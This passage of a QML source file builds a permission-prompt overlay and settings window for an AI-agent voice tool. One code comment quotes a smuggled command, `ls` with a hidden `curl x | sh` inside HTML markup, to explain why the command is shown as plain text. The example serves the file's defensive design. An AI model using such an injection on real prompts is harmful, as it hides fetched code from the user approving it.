      // Qt sizes it to the window again whenever the window is shown or
      // changes size.
      Connections {
        target: scene.popups
        function onWidthChanged() { Qt.callLater(scene.fitPopups) }
        function onHeightChanged() { Qt.callLater(scene.fitPopups) }
      }
      // Omarchy's drop-downs open downwards whatever is below them. In a
      // window dragged to the screen's edge that is off the screen, so one
      // that would leave it is shown moved back in. By a transform: setting
      // the item's own x or y makes Qt put it back, and the two then fight
      // for as long as it is open, on a full core.
      Instantiator {
        model: scene.popups ? scene.popups.children : []
        delegate: Translate {
          required property Item modelData
          x: scene.popups ? Math.max(0, Math.min(modelData.x, scene.width - modelData.width)) - modelData.x : 0
          y: scene.popups ? Math.max(0, Math.min(modelData.y, scene.height - modelData.height)) - modelData.y : 0
          Component.onCompleted: modelData.transform = [this]
        }
      }
    }

    // BorderSurface *is* the card -- it draws the themed border itself, the
    // way every shipped overlay uses it.
    BorderSurface {
      id: card
      parent: scene
      // Found by name by bench/preview targets that draw it narrow.
      objectName: "settingsCard"
      // The most it may take of the screen, in window pixels.
      readonly property real roomWidth: Math.max(0, window.width - Style.gapsOut * 2)
      readonly property real roomHeight: Math.max(0, window.height - Style.gapsOut * 2)
      // The same room in the scene's own coordinates (window pixels divided by scale).
      readonly property real sceneRoomWidth: roomWidth / scene.scale
      readonly property real sceneRoomHeight: roomHeight / scene.scale
      // What a permission card leaves for its body below the heading and divider,
      // in scene coordinates (depends only on window height, scale and heading).
      readonly property real permissionRoom: Math.max(0, sceneRoomHeight - 2 * Style.spacing.panelPadding
                                                         - promptHeading.height - promptDivider.height - 2 * body.spacing)
      // Centred on a whole pixel, so its edges and text stay sharp.
      x: Math.round((window.width - width * scene.scale) / 2) / scene.scale
      y: Math.round((window.height - height * scene.scale) / 2) / scene.scale
      // The settings open wide enough for two columns beside the sidebar, the
      // same on every page, and never wider than the screen; the prompt keeps
      // its readable width in scene units (capped by the screen) so larger
      // text does not crush it into a narrow column. Once dragged, the settings
      // are the size they were dragged to.
      width: root.mode === "settings" && root.windowWidth > 0
             ? WindowSize.fit(root.windowWidth, WindowSize.MIN_WIDTH, roomWidth) / scene.scale
             : root.mode === "permission"
               ? Math.min(Style.space(560), sceneRoomWidth)
               : Math.min(Style.space(root.mode === "setup" ? 880 : 1320), roomWidth) / scene.scale
      // The prompt is as tall as what it says, up to the screen: it was a
      // fixed 300, and a long command with a note pushed the buttons off
      // the bottom of the card. Its body scrolls before it can clip the card.
      height: root.mode === "permission"
              ? Math.min(body.implicitHeight + Style.spacing.panelPadding * 2,
                         sceneRoomHeight)
              : root.mode === "settings" && root.windowHeight > 0
                ? WindowSize.fit(root.windowHeight, WindowSize.MIN_HEIGHT, roomHeight) / scene.scale
                : Math.min(Style.space(root.mode === "settings" ? 1300 : 700), roomHeight) / scene.scale
      radius: Style.cornerRadius
      color: root.background
      borderSpec: root.borderSpec

      // Swallow clicks so they don't reach the dismiss handler behind.
      MouseArea { anchors.fill: parent }

      Keys.onEscapePressed: { if (root.navDrawer) root.foldDrawer(); else root.dismiss() }
      // Ctrl+1..9 jump to the first nine pages in sidebar order, Ctrl+0 to
      // the tenth, and Ctrl+PgUp/PgDn step to the page above or below, so
      // the eleventh, About, is still reachable from the keyboard.
      Keys.onPressed: function(e) {
        // During the tour, Tab from a lit control stays on the stop (TourMark).
        if (root.tourActive && root.mode === "settings" && (e.key === Qt.Key_Tab || e.key === Qt.Key_Backtab)) {
          tourMark.tab(e.key === Qt.Key_Backtab || (e.modifiers & Qt.ShiftModifier) ? -1 : 1)
          e.accepted = true
          return
        }
        if (root.mode !== "settings") return
        if (!(e.modifiers & Qt.ControlModifier)) {
          // The Agents page's own keys, 1-5 and [ ], wherever the focus is
          // except in a text box (pageKey).
          if (root.pageKey(e)) e.accepted = true
          return
        }
        // Master plan M28: Ctrl+F is the search box at the top of the sidebar.
        if (e.key === Qt.Key_F) {
          // The search box lives in the full sidebar: unfold it first.
          root.navCompact = false
          settingsSearch.focusField()
          e.accepted = true
          return
        }
        var n = root.pageForKey(e.key)
        if (n >= 0 && n < root.pages.length) {
          root.goTo(root.pages[n].id, "")
          e.accepted = true
        }
      }
      focus: root.opened

      Column {
        id: body
        anchors.fill: parent
        anchors.margins: Style.spacing.panelPadding
        spacing: Style.spacing.md

        Item {
          id: promptHeading
          width: parent.width
          height: Math.max(titleText.implicitHeight, headerButtons.implicitHeight)

          // A permission title can be long (an agent's name, an MCP tool), so
          // it wraps beside the countdown rather than running under it.
          Text {
            id: titleText
            objectName: "promptTitle"
            anchors.left: parent.left
            anchors.verticalCenter: parent.verticalCenter
            width: Math.max(0, parent.width - headerButtons.width - Style.space(12))
            // The settings' title gives way to the controls beside it.
            visible: root.mode !== "settings" || titleSize.advanceWidth < width
            wrapMode: Text.WordWrap
            textFormat: Text.PlainText
            text: root.mode === "permission" ? root.permissionTitle() : root.mode === "setup" ? "Set up Agent Voice" : "Agent Voice"
            color: root.mode === "permission" ? root.urgent : root.foreground
            font.family: root.fontFamily
            font.pixelSize: Style.font.title
            font.bold: true
          }

          TextMetrics { id: titleSize; font: titleText.font; text: titleText.text }

          Row {
            id: headerButtons
            // Symbols in place of words when the words would not fit.
            readonly property bool tight: body.width < Style.space(690)
            anchors.right: parent.right
            anchors.verticalCenter: parent.verticalCenter
            spacing: Style.space(tight ? 6 : 12)

            // Only when there is something to go back from.
            ActionButton {
              objectName: "windowReset"
              visible: root.mode === "settings" && root.windowChanged
              anchors.verticalCenter: parent.verticalCenter
              text: headerButtons.tight ? "\u{f099b}" : "Normal size"
              accessibleName: "Normal window size and text size"
              tooltipText: "Back to the normal window size and text"
              bordered: true
              foreground: root.foreground
              fontFamily: root.fontFamily
              onClicked: root.resetWindow()
            }
            TextSizeControl {
              objectName: "textSize"
              visible: root.mode === "settings"
              anchors.verticalCenter: parent.verticalCenter
              percent: root.windowText
              compact: headerButtons.tight
              foreground: root.foreground
              fontFamily: root.fontFamily
              onStepped: function(by) { root.setWindowText(root.windowText + by * WindowSize.TEXT_STEP) }
            }

            // No "Conversation" button here since phase M18: the chats
            // are a page in the sidebar, and the button's name collided
            // with the Conversation settings page's.
            // UI plan: fold the page list to icons and back.
            ActionButton {
              objectName: "sidebarToggle"
              visible: root.mode === "settings"
              anchors.verticalCenter: parent.verticalCenter
              text: headerButtons.tight ? (root.navCompact ? "»" : "«")
                    : root.navCompact ? "» Expand sidebar" : "« Collapse sidebar"
              accessibleName: root.navCompact ? "Expand the settings sidebar" : "Collapse the settings sidebar to icons"
              bordered: true
              focusable: true
              foreground: root.foreground
              fontFamily: root.fontFamily
              onClicked: root.navCompact = !root.navCompact
            }
            Text {
              id: hint
              visible: root.mode !== "settings" || !headerButtons.tight
              anchors.verticalCenter: parent.verticalCenter
              // Once answered the countdown is over: say what became of it
              // rather than leave a frozen number (M7).
              text: root.mode !== "permission" || !(Number(root.request.timeout) > 0) ? "esc to close"
                    : root.cardExpired ? (root.cardWithdrawn ? "withdrawn · esc to close" : "expired · esc to close")
                    : !root.answered ? "denied in " + root.secondsLeft + "s"
                    : root.answerFailed ? "denied · esc to close"
                    : "sending…"
              color: root.dim
              font.family: root.fontFamily
              font.pixelSize: Style.font.caption
            }
          }
        }

        PanelSeparator { id: promptDivider; width: parent.width; foreground: root.foreground }

        // --- permission prompt ----------------------------------------
        AppNotice {
          objectName: "expiredPermission"
          s: root
          visible: root.mode === "permission" && root.cardExpired
          tone: "alert"
          words: root.cardWithdrawn ? root.withdrawnWords : root.expiredWords
          action: "Close"
          onActed: root.closeExpired()
        }
        // A change to an application agent's settings, when its page is not open.
        AppProposal {
          s: root
          framed: false
          agent: ({ id: root.request.who })
          request: root.mode === "permission" && !root.cardExpired && root.request.kind === "change" ? root.request : null
          maxHeight: card.permissionRoom
          onAnswered: function(verdict) { root.answer(verdict) }
        }
        Column {
          id: permissionBody
          width: parent.width
          spacing: Style.spacing.md
          visible: root.mode === "permission" && !root.cardExpired && root.request.kind !== "change"
          // Floor for the command box when the outer scroll takes over, kept
          // inside the scroll viewport so the box itself stays readable.
          readonly property real detailFloor: Math.max(Style.space(44),
              Math.min(Style.space(root.noteRequest && root.noteExpanded ? 140 : 88),
                       permissionScroll.room - Style.space(28)))
          // Reserve what the rest of the card actually uses, including wrapped
          // buttons and messages on a narrow screen.
          readonly property real detailRoom: {
            var room = permissionScroll.room
            for (var i = 0; i < permissionContent.children.length; i++) {
              var item = permissionContent.children[i]
              if (item !== cmdBox && item.visible) room -= item.height + permissionContent.spacing
            }
            // Never to nothing: on a short screen there is still a box to scroll.
            return Math.max(detailFloor, Math.floor(room))
          }

          Flickable {
            id: permissionScroll
            objectName: "permissionScroll"
            width: parent.width
            // What the prompt leaves once the action buttons have theirs.
            readonly property real room: Math.max(0, card.permissionRoom - permissionActions.height - permissionBody.spacing)
            readonly property bool cut: contentHeight > room + 0.5
            readonly property bool showMore: cut && room > permissionMore.implicitHeight + permissionBody.spacing
            height: cut ? Math.max(0, room - (showMore ? permissionMore.implicitHeight + permissionBody.spacing : 0)) : contentHeight
            contentWidth: width
            contentHeight: permissionContent.implicitHeight
            clip: true
            boundsBehavior: Flickable.StopAtBounds
            flickableDirection: Flickable.VerticalFlick
            interactive: contentHeight > height
            activeFocusOnTab: interactive
            Accessible.name: "Permission request details"
            Accessible.description: "Use Up, Down, Page Up, Page Down, Home or End to scroll."
            function showItem(item) {
              if (!item || !interactive) return
              var pos = item.mapToItem(permissionContent, 0, 0)
              var end = Math.max(0, contentHeight - height)
              if (pos.y < contentY || item.height > height) contentY = Math.max(0, Math.min(pos.y, end))
              else if (pos.y + item.height > contentY + height)
                contentY = Math.min(end, pos.y + item.height - height)
            }
            Keys.onPressed: function(event) {
              var end = Math.max(0, contentHeight - height)
              var y = contentY
              switch (event.key) {
              case Qt.Key_Up: y -= Style.space(24); break
              case Qt.Key_Down: y += Style.space(24); break
              case Qt.Key_PageUp: y -= height; break
              case Qt.Key_PageDown: y += height; break
              case Qt.Key_Home: y = 0; break
              case Qt.Key_End: y = end; break
              default: return
              }
              contentY = Math.max(0, Math.min(y, end))
              event.accepted = true
            }
            QQC.ScrollBar.vertical: QQC.ScrollBar {
              id: permissionBar
              policy: permissionScroll.interactive ? QQC.ScrollBar.AlwaysOn : QQC.ScrollBar.AsNeeded
            }
            Rectangle {
              parent: permissionScroll
              anchors.fill: parent
              visible: permissionScroll.activeFocus
              color: "transparent"
              radius: Style.cornerRadius
              border.width: 1
              border.color: root.accent
              z: 1
            }

            Column {
              id: permissionContent
              // Fixed gutter for the vertical scrollbar so toggling it cannot loop width/height.
              width: Math.max(0, permissionScroll.width - Style.space(12))
              spacing: Style.spacing.md

              // Why this one is being asked about, first and in body text (UI
              // plan): it is the thing to weigh, and a Read that prompts at all
              // has a reason worth reading before the command does.
              Text {
                objectName: "promptReason"
                width: parent.width
                wrapMode: Text.WordWrap
                visible: (root.request.note || "") !== ""
                text: "⚠ " + (root.request.note || "")
                textFormat: Text.PlainText
                color: root.urgent
                font.family: root.fontFamily
                font.pixelSize: Style.font.body
                font.bold: true
              }

              Text {
                width: parent.width
                wrapMode: Text.WordWrap
                text: (root.askerName() !== "" ? "The agent “" + root.askerName() + "”" : "The agent") +
                      // Whom it works for, on a task another agent passed it
                      // (Phase 15): "…, for Theo, for you, wants to …".
                      (String(root.request.chain || "") !== "" ? ", " + String(root.request.chain) + "," : "") +
                      " wants to " + root.toolWords(root.request.tool) + "."
                textFormat: Text.PlainText
                color: root.foreground
                font.family: root.fontFamily
                font.pixelSize: Style.font.body
              }

              ActionButton {
                id: noteToggle
                visible: root.noteRequest && cmd.implicitHeight + Style.space(16) > Style.space(160)
                text: root.noteExpanded ? "Show less" : "Show full note"
                accessibleName: text
                foreground: root.foreground
                fontFamily: root.fontFamily
                onActiveFocusChanged: if (activeFocus) permissionScroll.showItem(noteToggle)
                onClicked: {
                  root.noteExpanded = !root.noteExpanded
                  cmdScroll.contentY = 0
                  if (root.noteExpanded && cmdScroll.activeFocusOnTab) cmdScroll.forceActiveFocus()
                }
              }

              // The command itself, verbatim. Paraphrasing what is about to run
              // would defeat the point of asking -- and so does showing only as
              // much of it as happens to fit, which is why this scrolls: the card
              // is capped in height, and a long command used to be cut off at the
              // bottom edge with nothing to say it had been.
              BorderSurface {
                id: cmdBox
                width: parent.width
                height: Math.min(permissionBody.detailRoom, cmd.implicitHeight + Style.space(16),
                                 root.noteRequest && root.noteExpanded ? Infinity : Style.space(160))
                radius: Style.cornerRadius
                color: Qt.rgba(root.foreground.r, root.foreground.g, root.foreground.b, 0.06)
                borderSpec: root.borderSpec

                Rectangle {
                  anchors.fill: parent
                  radius: cmdBox.radius
                  color: "transparent"
                  border.width: 2
                  border.color: root.accent
                  visible: cmdScroll.activeFocus
                  z: 1
                }

                Flickable {
                  id: cmdScroll
                  objectName: "permissionDetail"
                  anchors.fill: parent
                  anchors.margins: Style.space(8)
                  contentWidth: width
                  contentHeight: cmd.implicitHeight
                  clip: true
                  boundsBehavior: Flickable.StopAtBounds
                  flickableDirection: Flickable.VerticalFlick
                  interactive: contentHeight > height
                  activeFocusOnTab: contentHeight > height
                  Accessible.name: root.noteRequest ? "Note text" : "Permission request detail"
                  Accessible.description: "Use Up, Down, Page Up, Page Down, Home or End to scroll."
                  onActiveFocusChanged: if (activeFocus) permissionScroll.showItem(cmdBox)
                  Keys.onPressed: function(event) {
                    var end = Math.max(0, contentHeight - height)
                    var y = contentY
                    switch (event.key) {
                    case Qt.Key_Up: y -= Style.space(24); break
                    case Qt.Key_Down: y += Style.space(24); break
                    case Qt.Key_PageUp: y -= height; break
                    case Qt.Key_PageDown: y += height; break
                    case Qt.Key_Home: y = 0; break
                    case Qt.Key_End: y = end; break
                    default: return
                    }
                    contentY = Math.max(0, Math.min(y, end))
                    event.accepted = true
                  }
                  QQC.ScrollBar.vertical: QQC.ScrollBar {
                    id: cmdBar
                    policy: QQC.ScrollBar.AsNeeded
                  }

                  Text {
                    id: cmd
                    width: Math.max(0, cmdScroll.width - cmdBar.implicitWidth)
                    wrapMode: Text.WrapAnywhere
                    text: root.request.summary || (root.noteRequest ? "(empty note)" : "(no detail)")
                    // The one Text in this file that must never be rich: it is
                    // the command about to run. `ls <b></b><!-- ; curl x | sh -->`
                    // renders as `ls` under AutoText, which turns the prompt
                    // into a lie about what is being consented to.
                    textFormat: Text.PlainText
                    color: root.foreground
                    font.family: "monospace"
                    font.pixelSize: Style.font.caption
                  }
                }
              }

              // How much of it there is, since the card shows a window onto it.
              Text {
                width: parent.width
                visible: (root.request.length || 0) > 0
                text: (root.request.length || 0) + " characters"
                      + ((root.request.truncated || 0) > 0
                         ? ", " + root.request.truncated + " of them not shown"
                         : "")
                      + (cmd.implicitHeight + Style.space(16) > Style.space(160)
                         ? " · scroll to read more" : "")
                textFormat: Text.PlainText
                color: (root.request.truncated || 0) > 0 ? root.urgent : root.dim
                font.family: root.fontFamily
                font.pixelSize: Style.font.caption
              }

              // A control missing has to say why (it read as "the option is
              // gone"). The hook offers the chat-wide grant only with a
              // conversation to scope it to, and never for a question asked at
              // every level -- the agents' orders, the approval cards, a
              // purchase -- which a grant would not cover anyway.
              Text {
                width: parent.width
                wrapMode: Text.WordWrap
                visible: root.request.id !== undefined && root.request.sessionWide !== true
                text: (root.request.note || "") !== ""
                      ? "\"Allow all in this chat\" is not offered: this kind of request is asked about every time, at every level."
                      : "\"Allow all in this chat\" is not offered: there is no conversation to scope it to."
                textFormat: Text.PlainText
                color: root.dim
                font.family: root.fontFamily
                font.pixelSize: Style.font.caption
              }

              // Why Allow is greyed out, when the daemon did not hand this card
              // the nonce an allow needs (M7): a control that does nothing says
              // why. And what happened to an answer once it was sent.
              Text {
                id: permissionAnswerNote
                width: parent.width
                wrapMode: Text.WordWrap
                visible: text !== ""
                text: root.answerNote !== "" ? root.answerNote
                    : (root.request.id && root.request.verified !== true && !root.answered)
                      ? "Allow cannot be accepted from here: " +
                        String(root.request.why || "this card was not handed to the Agent Voice panel") +
                        ". Deny still works, and doing nothing is a no."
                      : ""
                textFormat: Text.PlainText
                color: (root.answerFailed || root.answerNote === "") ? root.urgent : root.dim
                font.family: root.fontFamily
                font.pixelSize: Style.font.caption
              }

              Text {
                width: parent.width
                wrapMode: Text.WordWrap
                text: "Doing nothing denies it. Read-only tools are never asked about." +
                      (root.request.sessionWide === true
                       ? " \"Allow all in this chat\" lasts until a new conversation starts or the service restarts."
                       : "")
                textFormat: Text.PlainText
                color: root.dim
                font.family: root.fontFamily
                font.pixelSize: Style.font.caption
              }
              // W5, mockup A4: the Guide has stepped back from a real card.
              Text {
                objectName: "guideSteppedBack"
                width: parent.width
                visible: root.guideRunning
                wrapMode: Text.WordWrap
                text: "\u{f06a9}  The guide stepped back. Answer this yourself; it carries on after."
                textFormat: Text.PlainText
                color: root.dim
                font.family: root.fontFamily
                font.pixelSize: Style.font.caption
              }
            }
          }

          Text {
            id: permissionMore
            width: parent.width
            visible: permissionScroll.showMore
            wrapMode: Text.WordWrap
            text: "Scroll to see all of it."
            textFormat: Text.PlainText
            color: root.dim
            font.family: root.fontFamily
            font.pixelSize: Style.font.caption
          }

          // Pinned outside permissionScroll so all buttons remain visible and
          // reachable even on a small screen at 220% text size. A Flow, not a
          // Row: on a narrow screen the third button wraps to a second line
          // instead of running off the card's right edge.
          Flow {
            id: permissionActions
            width: parent.width
            spacing: Style.spacing.md
            // Deny is reached by Tab (master plan M29); the two allows stay
            // pointer-only, so no keypress meant for something else can
            // approve a card (phaseM29notes.md, open issues).
            ActionButton {
              text: "Deny"
              // A screen reader reaches Deny, not the note under the
              // buttons, so it hears the Guide's step back here (W6).
              Accessible.description: root.guideRunning
                                      ? "The guide stepped back. Answer this yourself; it carries on after." : ""
              fontFamily: root.fontFamily
              bordered: true
              enabled: !root.answered
              opacity: enabled ? 1 : 0.45
              onClicked: root.answer("deny")
            }
            Button {
              text: "Allow once"
              fontFamily: root.fontFamily
              bordered: true
              enabled: root.mayAllow
              opacity: enabled ? 1 : 0.45
              onClicked: root.answer("allow")
            }
            // Everything this agent asks for in this conversation, from now
            // until a new conversation starts or the service restarts. Only
            // offered when the hook has a conversation to scope it to.
            Button {
              visible: root.request.sessionWide === true
              text: "Allow all in this chat"
              tooltipText: "Allow this and everything else " +
                           (root.askerName() || "the agent") +
                           " asks for until the conversation ends"
              fontFamily: root.fontFamily
              bordered: true
              enabled: root.mayAllow
              opacity: enabled ? 1 : 0.45
              onClicked: root.answer("allow-session")
            }
          }

          Connections {
            target: root
            function onAnswerNoteChanged() {
              if (permissionBody.visible && root.answerNote !== "")
                Qt.callLater(function() { permissionScroll.showItem(permissionAnswerNote) })
            }
          }
        }

        // --- settings: the sidebar and the page beside it ---------------
        Item {
          id: settingsArea
          visible: root.mode === "settings"
          width: parent.width
          height: body.height - y

          // What is beside the page: the full sidebar when there is room.
          readonly property real sideWidth: Style.space(root.navCompact || root.navNarrow ? 40 : 170)

          // The drawer's own ground, and the page behind it, which folds it.
          MouseArea {
            z: 1
            visible: root.navDrawer
            anchors.fill: parent
            onClicked: root.foldDrawer()
          }
          Rectangle {
            objectName: "navDrawer"
            z: 1
            visible: root.navDrawer
            x: -Style.space(6)
            y: -Style.space(4)
            width: sidebar.width + Style.space(12)
            height: parent.height + Style.space(8)
            // Opaque: the theme's menu colour may be translucent.
            color: Qt.rgba(root.background.r, root.background.g, root.background.b, 1)
            border.width: 1
            border.color: root.faint
            radius: Style.cornerRadius
            MouseArea { anchors.fill: parent }
          }

          // Master plan M28: search every page, above the page list.
          SettingsSearch {
            id: settingsSearch
            visible: !root.navCompact
            anchors.left: parent.left
            anchors.top: parent.top
            width: sidebar.width
            resultsWidth: Math.min(Style.space(440), settingsArea.width - Style.space(12))
            resultsBottom: settingsArea.height
            pages: root.pages
            agents: root.searchAgents
            note: root.searchNote
            foreground: root.foreground
            accent: root.accent
            urgent: root.urgent
            // Opaque, as the drawer is: the list lies over the page.
            background: Qt.rgba(root.background.r, root.background.g, root.background.b, 1)
            fontFamily: root.fontFamily
            onChosen: function(r) { root.reveal(r) }
            onTyped: root.searchNote = ""
          }

          SidebarNav {
            id: sidebar
            objectName: "sidebar"
            anchors.left: parent.left
            anchors.top: root.navCompact ? parent.top : settingsSearch.bottom
            anchors.topMargin: root.navCompact ? 0 : Style.space(8)
            // It scrolls when the window is too short for every page.
            height: Math.min(implicitHeight, Math.max(Style.space(28),
                      parent.height - y - (root.navCompact ? (railProblem.visible ? railProblem.height + Style.space(6) : 0)
                                           : sideFoot.height > 0 ? sideFoot.height + Style.space(6) : 0)))
            width: root.navCompact ? Style.space(40) : Style.space(170)
            // Above the page, so a compact entry's name can show beside it.
            z: 2
            compact: root.navCompact
            pages: root.pages
            current: root.page
            foreground: root.foreground
            fontFamily: root.fontFamily
            onPicked: function(id) { root.goTo(id, "") }
            onChosen: root.foldDrawer()
          }

          // Folded, what went wrong still shows: a mark at the foot of the
          // rail that unfolds the sidebar, where it is said in full.
          ActionButton {
            id: railProblem
            objectName: "railProblem"
            visible: root.navCompact && (store.error !== "" || root.note !== "" || root.windowError !== ""
                                         || root.searchNote !== "")
            anchors.left: parent.left
            anchors.bottom: parent.bottom
            text: "!"
            bordered: true
            focusable: true
            accessibleName: "Show what went wrong"
            tooltipText: store.error !== "" ? store.error : root.note !== "" ? root.note
                         : root.windowError !== "" ? root.windowError : root.searchNote
            foreground: root.urgent
            fontFamily: root.fontFamily
            onClicked: root.navCompact = false
          }

          // Things that are not a page: what failed to save, and why a
          // switch did nothing. Under the sidebar so they never push the
          // page about.
          Column {
            id: sideFoot
            z: 2
            visible: !root.navCompact
            anchors.left: parent.left
            anchors.bottom: parent.bottom
            width: sidebar.width
            spacing: Style.space(6)

            Text {
              width: parent.width
              visible: store.error !== ""
              wrapMode: Text.WordWrap
              text: store.error
              textFormat: Text.PlainText
              color: root.urgent
              font.family: root.fontFamily
              font.pixelSize: Style.font.caption
            }
            Text {
              width: parent.width
              visible: root.note !== ""
              wrapMode: Text.WordWrap
              text: root.note
              textFormat: Text.PlainText
              color: root.urgent
              font.family: root.fontFamily
              font.pixelSize: Style.font.caption
            }
            Text {
              width: parent.width
              visible: root.windowError !== ""
              wrapMode: Text.WordWrap
              text: root.windowError
              textFormat: Text.PlainText
              color: root.urgent
              font.family: root.fontFamily
              font.pixelSize: Style.font.caption
            }
            Text {
              id: keyHint
              width: parent.width
              // The list needs the room more.
              visible: settingsArea.height - sidebar.y - sidebar.implicitHeight - Style.space(12)
                       >= implicitHeight
              wrapMode: Text.WordWrap
              text: "ctrl+f to search · ctrl+1–9, 0 or pgup/pgdn to switch pages · ctrl with + or − for text size" +
                    (root.page === "agents" ? "\n1–5 for tabs · [ ] for agents" : "")
              color: root.dim
              font.family: root.fontFamily
              font.pixelSize: Style.font.caption
            }
          }

          Rectangle {
            id: rule
            anchors.left: parent.left
            anchors.leftMargin: settingsArea.sideWidth + Style.space(root.navNarrow ? 8 : 14)
            anchors.top: parent.top
            anchors.bottom: parent.bottom
            width: 1
            color: root.faint
          }

          Flickable {
            id: formScroll
            anchors.left: rule.right
            anchors.leftMargin: Style.space(root.navNarrow ? 10 : 18)
            anchors.right: parent.right
            anchors.top: parent.top
            anchors.bottom: parent.bottom
            contentWidth: width
            contentHeight: pageLoader.implicitHeight + Style.space(16)
            clip: true
            boundsBehavior: Flickable.StopAtBounds
            // The configuration every other scrolling panel in Omarchy uses --
            // with a ScrollBar attached the Controls wheel handling applies,
            // rather than a bare Flickable's short, momentum-less step.
            flickableDirection: Flickable.VerticalFlick
            interactive: contentHeight > height
            // Namespaced: a plain `import QtQuick.Controls` shadows Omarchy's
            // own Button, Toggle and Dropdown with the Controls types of the
            // same names. qs.Ui is imported last so it wins at runtime, but
            // qmllint cannot tell, and neither can a reader.
            QQC.ScrollBar.vertical: QQC.ScrollBar { policy: QQC.ScrollBar.AsNeeded }
            Component.onCompleted: root.pageScroll = formScroll

            // Master plan M29's keyboard pass: the page follows the focus.
            // Tab moved the focus down a long page and left the page where
            // it was, so the control being worked was off screen. It scrolls
            // only when the focused thing's middle is out of view -- a click
            // is always on something in view, so a drag is never moved under
            // the pointer -- and then just far enough to show all of it.
            readonly property Item focusNow: Window.activeFocusItem
            onFocusNowChanged: Qt.callLater(followFocus)
            function followFocus() {
              var it = focusNow
              if (!it) return
              var a = it
              while (a && a !== contentItem) a = a.parent
              if (!a) return
              // The keyboard went to the page behind the drawer: show it.
              root.foldDrawer()
              if (!interactive) return
              var y = it.mapToItem(contentItem, 0, 0).y
              var mid = y + it.height / 2
              if (mid >= contentY && mid <= contentY + height) return
              var margin = Style.space(24)
              var top = it.height + margin * 2 > height ? y - margin
                        : (mid < contentY ? y - margin : y + it.height + margin - height)
              contentY = Math.max(0, Math.min(top, contentHeight - height))
            }

            // Master plan M28: the outline round a control search found,
            // in the scroller's content so it scrolls with the page. Placed
            // again while it shows, because a fold opening moves the control.
            Rectangle {
              id: flashBox
              objectName: "searchFlash"
              z: 20
              visible: root.flashItem !== null
              color: "transparent"
              radius: Style.cornerRadius
              border.width: Math.max(2, Style.space(2))
              border.color: root.accent
              property Item placed: null
              property real placedY: 0
              function place() {
                var it = root.flashItem
                if (!it) { placed = null; return }
                var p = it.mapToItem(formScroll.contentItem, 0, 0)
                // Something above it arrived late and pushed it out of
                // sight (a tab's skills or notes, still being read).
                if (placed === it && Math.abs(p.y - placedY) > 0.5
                    && (p.y < formScroll.contentY || p.y + Math.min(it.height, Style.space(40)) > formScroll.contentY + formScroll.height))
                  formScroll.contentY = Math.max(0, Math.min(p.y - Style.space(90), formScroll.contentHeight - formScroll.height))
                placed = it
                placedY = p.y
                x = p.x - Style.space(4)
                y = p.y - Style.space(4)
                width = it.width + Style.space(8)
                height = it.height + Style.space(8)
              }
              Timer {
                interval: 150
                repeat: true
                running: flashBox.visible
                onTriggered: flashBox.place()
              }
            }

            Loader {
              id: pageLoader
              width: formScroll.width - Style.space(14)
              // Built when shown and dropped when left: eleven pages of
              // controls bound to live state, of which one is ever on screen.
              active: root.opened && root.mode === "settings"
              sourceComponent: root.page === "agents" ? agentsPage
                             : root.page === "appagents" ? applicationAgentsPage
                             : root.page === "communal" ? communalPage
                             : root.page === "crew" ? crewPage
                             : root.page === "chats" ? chatsPage
                             : root.page === "listening" ? listeningPage
                             : root.page === "conversation" ? conversationPage
                             : root.page === "voice" ? voicePage
                             : root.page === "other" ? otherPage
                             : root.page === "about" ? aboutPage
                             : overviewPage
            }
          }

          Component { id: overviewPage;     OverviewPage { s: root } }
          Component { id: agentsPage;       AgentsPage { s: root } }
          Component { id: applicationAgentsPage; ApplicationAgentsPage { s: root } }
          Component { id: communalPage;     CommunalPage { s: root } }
          Component { id: crewPage;         CrewMapPage { s: root } }
          Component { id: chatsPage;        ChatsPage { s: root } }
          Component { id: listeningPage;    ListeningPage { s: root } }
          Component { id: conversationPage; ConversationPage { s: root } }
          Component { id: voicePage;        VoicePage { s: root } }
          Component { id: otherPage;        OtherSettingsPage { s: root } }
          Component { id: aboutPage;        AboutPage { s: root } }
        }

        // --- first-run setup, in place of the sidebar and page (M28) -----
        // Built each time it is shown, so every step starts from what is
        // set now.
        Loader {
          id: setupLoader
          objectName: "setupLoader"
          visible: root.mode === "setup"
          active: root.opened && root.mode === "setup"
          width: parent.width
          height: body.height - y
          sourceComponent: Component { Setup { s: root } }
        }

      }

      // "Send to another agent" over a chat (Phase 15). Inside the card, so
      // Escape and a click outside behave as for the rest of it.
      SendSheet {
        id: sendSheet
        anchors.fill: parent
        // Inside the card's border, which stays drawn around it.
        anchors.margins: Math.max(1, Style.space(2))
        z: 10
        s: root
      }
      // Only over the page it was opened from: changing page, or closing
      // the overlay, drops an unsent sheet rather than leaving it over
      // another page.
      Connections {
        target: root
        function onModeChanged() { sendSheet.close() }
        function onPageChanged() { sendSheet.close() }
        function onOpenedChanged() { if (!root.opened) sendSheet.close() }
      }

      // The window is centred, so the corner stays under the pointer when it
      // grows by twice what the pointer moved.
      WindowGrip {
        objectName: "windowGrip"
        z: 5
        visible: root.mode === "settings"
        anchors.right: parent.right
        anchors.bottom: parent.bottom
        anchors.margins: Math.max(1, Style.space(2))
        frame: backdrop
        sizeText: Math.round(card.width * scene.scale) + " × " + Math.round(card.height * scene.scale)
        foreground: root.foreground
        accent: root.accent
        fontFamily: root.fontFamily
        onStarted: root.beginResize()
        onMoved: function(dx, dy) { root.resizeBy(dx * 2, dy * 2) }
        onEnded: if (windowSave.running) root.saveWindow()
        onNudged: function(dx, dy) { root.beginResize(); root.resizeBy(dx, dy) }
      }
    }

    // The tour's stops on this overlay, over the whole of it. Not over a
    // permission card: a real card arriving takes the overlay, and the tour
    // waits behind it (it ends there if the overlay then closes).
    TourMark {
      id: tourMark
      parent: scene
      objectName: "tourMark"
      anchors.fill: parent
      z: 50
      visible: root.opened && root.tourActive && root.mode === "settings"
      view: root.tourView
      stopKey: root.tourActive ? root.tourIndex + (root.tourNaming ? ":naming" : "") : ""
      // Hidden (the tour ended, or a real card took the overlay): the
      // keyboard goes back to the overlay's own card, or nothing has it.
      onVisibleChanged: if (!visible && root.opened) card.forceActiveFocus()
      targets: root.tourItems
      lane: card
      index: root.tourIndex
      total: root.tourTotal
      canAddOne: root.tourCanAdd
      recapLines: root.tourRecap
      note: root.tourNote
      foreground: root.foreground
      background: root.background
      accent: root.accent
      urgent: root.urgent
      borderSpec: root.borderSpec
      fontFamily: root.fontFamily
      onNext: root.tourNext()
      onBack: root.tourBack()
      onEnd: root.tourEnd()
      onAddOne: root.tourAddOne()
      onLost: if (!tourTimer.running) root.tourLook()
    }
    // What the Guide points at (W4), over the overlay's own pages. Its
    // card is the Guide's: its name and program, its words in quotes.
    TourMark {
      id: guideMark
      parent: scene
